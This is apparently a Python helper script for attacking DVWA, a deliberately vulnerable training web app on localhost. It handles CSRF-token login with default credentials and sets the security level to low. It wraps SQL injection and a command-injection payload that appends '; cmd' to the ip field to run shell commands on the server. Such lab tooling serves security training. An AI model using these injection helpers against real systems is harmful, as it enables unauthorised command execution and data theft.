#!/usr/bin/env python3
"""Reusable DVWA session helper with CSRF handling."""
import requests, re

class DVWASession:
    def __init__(self, url="http://127.0.0.1:8080"):
        self.url = url
        self.session = requests.Session()
    
    def login(self, username="admin", password="password"):
        """Login with CSRF token handling."""
        r = self.session.get(f"{self.url}/login.php")
        token = re.search(r"name='user_token' value='([a-f0-9]+)'", r.text)
        data = {
            "username": username, "password": password,
            "Login": "Login",
            "user_token": token.group(1) if token else ""
        }
        r = self.session.post(f"{self.url}/login.php", data=data)
        return "logout" in r.text
    
    def set_security(self, level="low"):
        """Set DVWA security level."""
        self.session.get(f"{self.url}/security.php?security={level}&seclev_submit=Submit")
    
    def sqli(self, payload):
        """SQL Injection helper."""
        r = self.session.get(f"{self.url}/vulnerabilities/sqli/",
                           params={"id": payload, "Submit": "Submit"})
        names = re.findall(r"First name: (.+?)<br", r.text)
        surnames = re.findall(r"Surname: (.+?)</pre", r.text)
        return list(zip(names, surnames))
    
    def cmd_exec(self, cmd):
        """Command injection helper."""
        r = self.session.get(f"{self.url}/vulnerabilities/exec/",
                           params={"ip": f"127.0.0.1; {cmd}", "Submit": "Submit"})
        match = re.search(r"<pre>(.+?)</pre>", r.text, re.DOTALL)
        if match:
            lines = [l for l in match.group(1).split("\n") 
                    if not l.strip().startswith(("PING", "---", "rtt", "packets"))]
            return "\n".join(lines).strip()
        return ""
